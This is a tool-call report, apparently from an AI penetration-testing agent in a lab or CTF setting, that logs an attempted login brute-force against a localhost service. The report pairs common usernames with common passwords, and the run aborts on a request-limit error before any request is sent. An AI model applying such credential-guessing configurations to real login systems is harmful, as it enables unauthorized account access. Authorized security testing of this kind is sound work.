# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MoipmvEUyD0HpfC149YVqTzkAJ
- **Identifier**: login_bruteforce_common

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: '{"username":"{{params(u)}}","password":"{{params(p)}}"}'
concurrent: 5
content-type: application/json
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 30
method: POST
query: {}
redirect-times: 3
regexp-match: Login successful|userID|flag
runtime_id: e119de6d-4522-4e12-b239-d605f5525aca
timeout: 10
url: http://127.0.0.1:5003/login
variables:
    p:
        - admin
        - password
        - "123456"
        - admin123
        - medguard
        - doctor
        - nurse
        - prescription
        - letmein
        - "12345678"
    u:
        - admin
        - doctor
        - nurse
        - user
        - test
        - medguard
``````````

## Execution Result Preview

``````````
OBSERVATIONS:
exec yakc with code failed: Panic Stack:
__yak_main__
505 |     if fuzztag {
 506 |         rows, renderErr = fuzz.RenderHTTPFields(fields, variables, maxRequests, requestCtx)
 507 |         if renderErr != nil {
 508 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 509 |         }
 510 |     }
 511 |     for _, row := range rows {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 30. max-requests=30; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.[error] exec yakc with code failed: Panic Stack:
__yak_main__
505 |     if fuzztag {
 506 |         rows, renderErr = fuzz.RenderHTTPFields(fields, variables, maxRequests, requestCtx)
 507 |         if renderErr != nil {
 508 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 509 |         }
 510 |     }
 511 |     for _, row := range rows {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 30. max-requests=30; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/4_do_http_request_login_bruteforce_common/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/4_do_http_request_login_bruteforce_common/result.txt
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/4_do_http_request_login_bruteforce_common/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/4_do_http_request_login_bruteforce_common/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/4_do_http_request_login_bruteforce_common/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/4_do_http_request_login_bruteforce_common/result.txt)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/4_do_http_request_login_bruteforce_common/manifest.json)
